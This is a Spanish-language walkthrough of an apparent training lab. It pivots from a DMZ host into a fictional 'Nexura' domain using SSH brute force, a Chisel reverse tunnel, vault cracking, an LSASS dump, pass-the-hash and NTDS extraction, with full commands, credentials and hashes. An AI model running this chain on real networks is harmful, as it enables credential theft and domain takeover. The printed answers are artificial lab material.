

## Evaluación de Habilidades

`Betty Jayde` trabaja en el sitio [`Nexura LLC`]. Sabemos que utiliza la contraseña `Texas123!@#` en múltiples sitios web y creemos que podría estar reutilizándola en el trabajo. El objetivo es infiltrarse en la red de Nexura y obtener acceso de ejecución de comandos en el Controlador de Dominio.
Los siguientes hosts están dentro del alcance de esta evaluación:

| Host     | Dirección IP                                                  |
| -------- | ----------------------------------------------------------- |
| `DMZ01`  | `10.129.*.*` **(Externa)**, `172.16.119.13` **(Interna)** |
| `JUMP01` | `172.16.119.7`                                              |
| `FILE01` | `172.16.119.10`                                             |
| `DC01`   | `172.16.119.11`                                             |

---

## Pivote Inicial

Los hosts internos (`JUMP01`, `FILE01`, `DC01`) residen en una subred privada que no es directamente accesible desde nuestro host de ataque. El único sistema accesible externamente es `DMZ01`, que tiene una segunda interfaz de red conectada a la red interna.

Esta segmentación refleja una configuración clásica de DMZ, donde los servicios de cara al público están aislados de la infraestructura interna.

Para llegar a los sistemas internos, primero debemos establecer acceso a `DMZ01`. Desde ahí, podemos hacer **pivoting** de nuestro tráfico a través del host comprometido hacia la red privada. Esto permite que nuestras herramientas se comuniquen con los hosts internos como si fueran directamente accesibles. Después de comprometer el host de la DMZ, consulta el módulo `cheatsheet` para los comandos necesarios para configurar el pivote y continuar con la evaluación.

---

### Pregunta

**¿Cuál es el hash NTLM de `NEXURA\Administrator`?**

---

## Enumeración de Puertos con Nmap

```powershell
nmap -p- --open --min-rate 5000 -Pn -n -sSVC 10.129.19.54
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 71:08:b0:c4:f3:ca:97:57:64:97:70:f9:fe:c5:0c:7b (RSA)
|   256 45:c3:b5:14:63:99:3d:9e:b3:22:51:e5:97:76:e1:50 (ECDSA)
|_  256 2e:c2:41:66:46:ef:b6:81:95:d5:aa:35:23:94:55:38 (ED25519)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Observamos que **solo el puerto `22/SSH` está abierto**.

---

## Descubrimiento de Usuario y Acceso SSH

Ya tenemos el nombre `Betty Jayde` y la contraseña `Texas123!@#`, que podría estar reutilizada.
Primero, necesitamos descubrir el nombre de usuario correcto. Para esto, usamos dos herramientas:

1. **Username-Anarchy** – Genera una lista de posibles nombres de usuario basados en convenciones de nomenclatura comunes.
2. **Hydra** – Realiza autenticación por fuerza bruta contra el servicio SSH.

---

 **Generar Diccionario de Usuarios con Username-Anarchy**

```powershell
./username-anarchy --input name.list > names.list
```

Nombres de usuario generados:

```bash
cat names.list
betty
bettyjayde
betty.jayde
bettyjay
bettjayd
bettyj
b.jayde
bjayde
jbetty
j.betty
jaydeb
jayde
jayde.b
jayde.betty
bj
```

---

### Fuerza Bruta SSH con Hydra

```powershell
hydra -L names.list -p 'Texas123!@#' ssh://10.129.19.54
```

```
[22][ssh] host: 10.129.19.54   login: jbetty   password: Texas123!@#
```

---

## Proxy SOCKS vía SSH

```bash
ssh -D 9505 jbetty@10.129.19.54
```

La opción `-D` crea un proxy SOCKS que cifra y redirige el tráfico de aplicaciones a través del servidor SSH.

---

## Descubrimiento de Credenciales

Mientras enumeramos el sistema, inspeccionamos `.bash_history` y descubrimos credenciales del usuario `hwilliam`:

```bash
cat .bash_history

sshpass -p "dealer-screwed-gym1" ssh hwilliam@file01
```

---

## Pivoting con Chisel

Usamos **Chisel** para crear reenvío de puertos dinámico y redirigir tráfico hacia nuestra máquina de ataque.

 **Chisel en la Máquina Atacante**

```bash
sudo ./chisel server --reverse
```

```
2025/10/24 03:06:01 server: Reverse tunnelling enabled
2025/10/24 03:06:01 server: Fingerprint r+u0frDqCY1FqPt3OJwGn4MKqb6tZFkQXqWgKCzJNuA=
2025/10/24 03:06:01 server: Listening on http://0.0.0.0:8080
2025/10/24 03:07:03 server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

### Chisel en la Máquina Víctima

```bash
jbetty@DMZ01:~$ ./chisel client 10.10.15.9:8080 R:socks
```

```
2025/10/24 08:06:31 client: Connecting to ws://10.10.15.9:8080
2025/10/24 08:06:35 client: Connected (Latency 91.732951ms)
```

---

## Configuración de Proxychains

Editar `/etc/proxychains4.conf`:

```bash
proxy_dns
dynamic_chain
#strict_chain
[ProxyList]
socks5  127.0.0.1 1080
```

Verificar el listener SOCKS:

```bash
ss -ltnp | grep 1080 || lsof -i :1080
```

---

## Enumeración de Puertos en FILE01

```bash
proxychains4 nmap -sT -Pn -p 1-1000 172.16.119.10
```

El puerto `445` está abierto y hay credenciales válidas disponibles.

---

## Enumeración SMB con CrackMapExec

```bash
proxychains crackmapexec smb 172.16.119.10 -u hwilliam -p 'dealer-screwed-gym1' --shares
```

```
SMB 172.16.119.10 445 FILE01 [+] nexura.htb\hwilliam:dealer-screwed-gym1
```

Recursos compartidos descubiertos:

```
HR        READ,WRITE
PRIVATE   READ,WRITE
TRANSFER  READ,WRITE
```

---

## Descubrimiento del Vault de Contraseñas

En el recurso compartido `HR`, encontramos el archivo:

```
Employee-Passwords_OLD.psafe3
```

 **Descargar el Archivo**

```bash
proxychains4 smbclient //172.16.119.10/HR -U 'NEXURA\\hwilliam%dealer-screwed-gym1' -I 172.16.119.10 -m SMB2
```

```bash
get Employee-Passwords_OLD.psafe3
```

---

## Crackeando el Vault de Contraseñas

Extraer el hash:

```bash
pwsafe2john Employee-Passwords_OLD.psafe3 > pass.txt
```

Crackear con John the Ripper:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt pass.txt
```

```
michaeljackson (Employee-Passwords_OLD)
```

---

## Abrir el Vault de PasswordSafe

```bash
pwsafe Employee-Passwords_OLD.psafe3
```

<img src="/budahacksecurity/uploads/md_images/password_attack/ps1.png" style="max-width:100%; border-radius:8px;">

Credenciales extraídas:

```bash
bdavid    -> caramel-cigars-reply1
stom      -> fails-nibble-disturb4
hwilliam  -> warned-wobble-occur8
jbetty    -> xiao-nicer-wheels5
```

---

## Pivote hacia JUMP01 (RDP)

Usando **Remmina**:

```bash
proxychains4 remmina
```

<img src="/budahacksecurity/uploads/md_images/password_attack/ps3.png" style="max-width:100%; border-radius:8px;">

---

## Volcado de Credenciales de LSASS

Desde el **Administrador de Tareas**:

1. Abrir *Procesos*
2. Clic derecho en **Local Security Authority Process**
3. Seleccionar **Create dump file**

<img src="/budahacksecurity/uploads/md_images/password_attack/ps2.png" style="max-width:100%; border-radius:8px;">

Transferir `lsass.dmp` mediante una carpeta compartida:

<img src="/budahacksecurity/uploads/md_images/password_attack/ps4.png" style="max-width:100%; border-radius:8px;">

---

## Extraer Hashes con Pypykatz

```bash
pypykatz lsa minidump lsass.DMP > pypikataz.txt
```

Hash NTLM del usuario `stom`:

```bash
21ea958524cfd9a7791737f8d2f764fa
```

---

## Pass-the-Hash (Controlador de Dominio)

```bash
proxychains xfreerdp3 /v:172.16.119.11 /u:NEXURA\stom /pth:21ea958524cfd9a7791737f8d2f764fa
```

Verificar membresía de grupo:

```cmd
net user stom
```

El usuario `stom` es **Domain Admin**.

---

## Extracción de NTDS

Crear una shadow copy:

```cmd
vssadmin CREATE SHADOW /For=C:
```

Copiar NTDS y SYSTEM:

```powershell
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\Users\Administrator\NTDS.dit
reg save HKLM\system C:\Users\Administrator\system.save
```

<img src="/budahacksecurity/uploads/md_images/password_attack/ps5.png" style="max-width:100%; border-radius:8px;">

---

## Volcar el Hash del Administrator

```bash
impacket-secretsdump -ntds NTDS.dit -system system.save LOCAL
```

Hash NTLM de `NEXURA\Administrator`:

```bash
36e09e1e6ade94d63fbcab5e5b8d6d23
```
